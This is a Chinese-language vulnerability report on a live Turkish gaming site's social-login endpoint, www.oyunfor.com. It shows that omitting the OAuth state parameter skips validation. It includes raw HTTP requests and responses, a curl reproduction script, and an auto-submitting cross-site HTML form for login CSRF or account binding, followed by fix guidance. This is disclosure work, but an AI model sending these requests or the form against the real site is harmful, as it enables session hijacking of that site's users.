# 社交登录回调 OAuth state 缺省即跳过校验 → 登录 CSRF 原语

入口：`POST /kullanicilar/socialLogin`
Content-Type: `application/x-www-form-urlencoded`
认证：无需登录、无 Cookie、无 CSRF token、无 Turnstile（匿名 urlencoded 体即可）

## 1. 基线：服务端确实生成并依赖 state

```http
POST /kullanicilar/socialLogin HTTP/2
Host: www.oyunfor.com
Content-Type: application/x-www-form-urlencoded

Provider=TwitchTV
```

响应（实测）：

```
HTTP 302
Location: https://id.twitch.tv/oauth2/authorize?response_type=code&client_id=<client_id>
          &redirect_uri=https%3A%2F%2Fwww.oyunfor.com%2Fcallback%2Flogin%2Ftwitch
          &scope=user%3Aread%3Aemail&state=HA-23L1EHWO6CXRDB98YG5SN4TZ0J7KUIPAVMFQ
```

→ 正常流由服务端生成 state 并按会话下发。

## 2. 阳性对照：携带 state 时确实校验

```http
POST /kullanicilar/socialLogin HTTP/2
Host: www.oyunfor.com
Content-Type: application/x-www-form-urlencoded

Provider=TwitchTV&code=zzq-invalid-a1&state=zzqstate1
```

响应（实测 200 / 130B / md5 e9070817e3e5b7785ec3681fb11dd49b）：

```
The authorization state [state=zzqstate1] of this page is either invalid or has already been consumed.
```

## 3. 绕过：省略 state → 校验被跳过，直达 provider code 兑换

```http
POST /kullanicilar/socialLogin HTTP/2
Host: www.oyunfor.com
Content-Type: application/x-www-form-urlencoded

Provider=TwitchTV&code=zzq-invalid-a1
```

响应（实测 200 / 172B / md5 a377db8c632bfcd006d302f476c0bf68）：

```
Unable to exchange code for API access token. HTTP error 400.
Raw Provider API response: {"status":400,"message":"Invalid authorization code"}
```

→ 该文案只可能由真实 provider 的 token 端点返回，证明请求已进入「code 兑换」而不是 state 校验分支。

## 4. 多 provider 一致（Google 分支同现象）

```http
POST /kullanicilar/socialLogin HTTP/2
Host: www.oyunfor.com
Content-Type: application/x-www-form-urlencoded

Provider=Google&code=ABC
```

响应（实测 200 / 195B）：

```json
{"error":"invalid_grant","error_description":"Malformed auth code."}
```

Facebook 分支无 code 时 302 到 facebook.com/dialog/oauth，且 redirect_uri 固定为本站（客户端传入的 redirect_uri 被忽略）。

## 5. 复现脚本

```bash
T=https://www.oyunfor.com; U='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36'
P='-sS -k --noproxy * -A '"'"$U"'"' -X POST'

# a) 基线
curl $P "$T/kullanicilar/socialLogin" --data 'Provider=TwitchTV' -o /dev/null -D - | grep -iE '^(HTTP|location)'

# b) 带 state（应报 state invalid）
curl $P "$T/kullanicilar/socialLogin" --data 'Provider=TwitchTV&code=zzq-invalid-a1&state=zzqstate1'

# c) 去掉 state（应报 provider 兑换失败 = 绕过成立）
curl $P "$T/kullanicilar/socialLogin" --data 'Provider=TwitchTV&code=zzq-invalid-a1'

# d) 另一 provider 复核
curl $P "$T/kullanicilar/socialLogin" --data 'Provider=Google&code=ABC'
```

## 6. 从「state 可省略」推到「登录 CSRF / 账号绑定」

前置：验证者自持一枚**自己的**第三方账号（如 Twitch/Google）。

1. 验证者正常发起一次社交登录（第 1 步的 302），在回调 `https://<目标>/callback/login/twitch?code=<ATTACKER_CODE>&state=...` 到达前用自己的代理/浏览器拦下 `<ATTACKER_CODE>`（不要把它兑掉）。
2. 向受害者浏览器投递跨站 auto-submit 表单：

```html
<form action="https://www.oyunfor.com/kullanicilar/socialLogin" method="post">
  <input name="Provider" value="TwitchTV">
  <input name="code" value="<ATTACKER_CODE>">
  <input type="submit">
</form>
<script>document.forms[0].submit()</script>
```

3. 服务端因无 state 跳过校验，把攻击者的第三方身份登进受害者当前会话（或绑定到其本地账号）。

## 7. 判据与边界

- 成立判据：只有第 3 步「省略 state」时回包才变成 provider 错误文案；第 2 步带 state 时仍是本站 state 报错。二者必须是同一 code、同一会话下的单变量对照。
- 未完成的部分：用真实 code 换出受害者会话需要一枚可用 code，本条目**只证明 state 校验缺失**，未实测账号接管，不要写成「已接管」。
- 修复方向：state 缺失应直接拒绝（缺参数=校验失败），而不是把校验整段跳过；同时 state 应绑定会话并在兑换后一次性失效。
- 常见假阴性：走系统/平台代理导致 body 被改写；目标已改回「缺 state 即拒」；provider 分支被服务端禁用（回 302 到登录页）。